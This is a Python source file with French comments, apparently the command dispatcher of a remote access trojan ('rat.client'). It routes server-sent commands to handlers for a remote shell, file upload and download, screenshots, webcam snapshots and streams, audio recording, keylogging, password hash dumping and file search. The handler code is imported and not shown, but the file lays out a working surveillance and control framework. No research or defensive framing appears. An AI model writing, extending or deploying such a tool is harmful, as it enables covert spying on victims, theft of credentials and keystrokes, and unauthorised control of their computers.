"""Route les commandes reçues du serveur vers leur handler.

Chaque handler reçoit ``(args, ctx)`` et retourne un dictionnaire de résultat
``{"ok": bool, "output": str, "error": str | None}`` qui sera renvoyé au serveur
en message ``RESULT``. Une exception dans un handler est capturée et convertie
en résultat d'erreur, pour que l'agent reste opérationnel.
"""

from __future__ import annotations

import logging
from typing import Any, Callable

from client.commands.audio_cmd import handle_record_audio
from client.commands.capture_cmd import (
    handle_screenshot,
    handle_webcam_snapshot,
    handle_webcam_stream,
)
from client.commands.file_transfer import handle_download, handle_upload
from client.commands.help_cmd import handle_help
from client.commands.hashdump_cmd import handle_hashdump
from client.commands.keylogger_cmd import handle_keylogger
from client.commands.network_cmd import handle_ipconfig
from client.commands.search_cmd import handle_search
from client.commands.shell_cmd import handle_shell
from client.context import ClientContext

log = logging.getLogger("rat.client.dispatcher")

CommandHandler = Callable[[list[str], ClientContext], dict[str, Any]]

_HANDLERS: dict[str, CommandHandler] = {
    "help": handle_help,
    "download": handle_download,
    "upload": handle_upload,
    "shell": handle_shell,
    "ipconfig": handle_ipconfig,
    "screenshot": handle_screenshot,
    "search": handle_search,
    "hashdump": handle_hashdump,
    "keylogger": handle_keylogger,
    "webcam_snapshot": handle_webcam_snapshot,
    "webcam_stream": handle_webcam_stream,
    "record_audio": handle_record_audio,
}


def dispatch(payload: dict[str, Any], ctx: ClientContext) -> dict[str, Any]:
    """Route le payload d'une ``COMMAND`` vers le handler approprié.

    Retourne toujours un dictionnaire ``{"ok": bool, "output": str, "error": str | None}``.
    """
    command = str(payload.get("command", "")).strip().lower()
    args = [str(a) for a in (payload.get("args") or [])]
    handler = _HANDLERS.get(command)
    if handler is None:
        return {"ok": False, "output": "", "error": f"commande inconnue: {command!r}"}
    try:
        return handler(args, ctx)
    except Exception as exc:  # noqa: BLE001 — filet de sécurité de l'agent
        log.exception("erreur non gérée dans la commande %r", command)
        return {"ok": False, "output": "", "error": f"erreur interne: {exc}"}
